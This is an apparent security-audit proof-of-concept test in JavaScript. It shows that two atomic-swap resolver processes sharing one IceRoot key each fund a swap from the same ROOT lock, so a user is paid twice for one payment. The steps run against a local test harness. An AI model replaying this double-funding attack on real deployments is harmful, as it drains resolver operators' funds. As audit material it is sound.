// PoC 6 (Medium, needs a deployment practice: two resolver processes sharing one IceRoot key, e.g.
// an operator serving two escrows, the old and the new deployment with a higher cap, or two EVM
// chains, from one ROOT inventory). A sale's ROOT lock names only the recipient, amount, hash lock
// and expiry: nothing in it says which market it was made for. "One lock id backs one swap" is
// enforced inside one process (lockTaken, the journal); a second process with the same IceRoot
// address accepts the same lock for a request with the same hash lock in its own market. One ROOT
// lock is then funded twice; the user claims both token locks with one secret, the resolver can
// claim its ROOT once.
// Asserts the attack SUCCEEDS on r10 (patch 07 makes the processes share a claim on each lock id).
import { test } from "node:test";
import assert from "node:assert/strict";
import { dirname, join } from "node:path";
import { setup, startBot, hardhatKey, newSecret, iceAddress, ROOT, sleep, ETH } from "../../test/helpers/resolver-harness.mjs";
import { makeRequest, makeTake } from "../../src/board/events.mjs";
import { newBoardKey } from "../../src/board/nostr.mjs";
import { NATIVE } from "../../src/evm.mjs";

test("one ROOT lock funds two swaps when two resolver processes share an IceRoot key", async () => {
  const env = await setup();
  // The same operator, a second market (another escrow on the same chain), another EVM key, the
  // same IceRoot seed and the same data directory, as one would run two processes side by side.
  const escrow2 = await env.evm.deploy("SwapEscrow", ["0x0000000000000000000000000000000000000000", [NATIVE], [100n * ETH]]);
  const config2 = { ...env.config, name: "audit resolver 2", stateFile: join(dirname(env.config.stateFile), "state-market2.json"), evm: { ...env.config.evm, escrow: escrow2.address } };
  const bot2 = await startBot(config2, hardhatKey(9), env.resolverIceSeed);
  try {
    assert.equal(bot2.iceAddress, env.resolverIce, "both processes receive ROOT at one IceRoot address");
    const userIce = await iceAddress("6a".repeat(32));
    env.ice.setBalance(userIce, 5_000n * ROOT);
    const userEvm = env.evm.accounts[4];
    const { secret, hashLock } = newSecret();
    const rootAmount = 1_000n * ROOT;
    const ask = async (escrow) => {
      const boardSecret = newBoardKey();
      const r0 = { side: "sell", rootAmount: String(rootAmount), userIce, userEvm, token: NATIVE, escrow, evmChainId: 31337, iceGenesis: env.market.iceGenesis, hashLock };
      const ev = makeRequest(boardSecret, r0);
      await env.userPool.publish(ev);
      const request = { ...r0, id: ev.id, pubkey: ev.pubkey };
      return { boardSecret, request, quote: await env.waitQuote(ev.id) };
    };
    const a = await ask(env.evm.escrow.address);
    const b = await ask(escrow2.address);
    assert.ok(a.quote && b.quote, "both markets quote the same hash lock (each process sees it once)");
    // ONE ROOT lock, final, for the shared IceRoot address.
    const lockId = env.ice.addLock({ sender: userIce, recipient: env.resolverIce, amount: rootAmount, hashLock, expiryHeight: env.ice.state.height + 3600, createdHeight: env.ice.state.height - 5 });
    for (const x of [a, b]) await env.userPool.publish(makeTake(x.boardSecret, { request: x.request, quote: x.quote, lockId }));
    await sleep(300);
    for (let i = 0; i < 4; i++) {
      await env.resolver.tick();
      await bot2.tick();
      await sleep(200);
    }
    const l1 = (await env.evm.locks({ recipient: userEvm })).filter((l) => l.hashLock === `0x${hashLock}`);
    const l2 = (await env.evm.pub.getContractEvents({ address: escrow2.address, abi: escrow2.abi, eventName: "Locked", fromBlock: 0n })).filter((l) => l.args.hashLock === `0x${hashLock}`);
    assert.equal(l1.length + l2.length, 2, "one ROOT lock was funded twice");
    // The user claims both with one secret.
    const before = await env.evm.balance(userEvm);
    await env.evm.escrow.as(0).write("claim", [l1[0].lockId, `0x${secret}`]);
    await escrow2.as(0).write("claim", [l2[0].args.lockId, `0x${secret}`]);
    const got = (await env.evm.balance(userEvm)) - before;
    for (let i = 0; i < 3; i++) {
      await env.resolver.tick();
      await bot2.tick();
      await sleep(200);
    }
    const claims = env.ice.state.submitted.filter((t) => t.kind === "htlc-claim" && t.operation.lockId === lockId);
    console.log(`user paid ${rootAmount / ROOT} ROOT once and received ${got} wei (two token locks); ROOT claims: ${claims.map((c) => c.outcome).join(", ")}`);
    assert.equal(got, 2n * BigInt(a.quote.tokenAmount), "the user received two token amounts for one ROOT lock");
  } finally {
    bot2.stop();
    await env.close();
  }
});
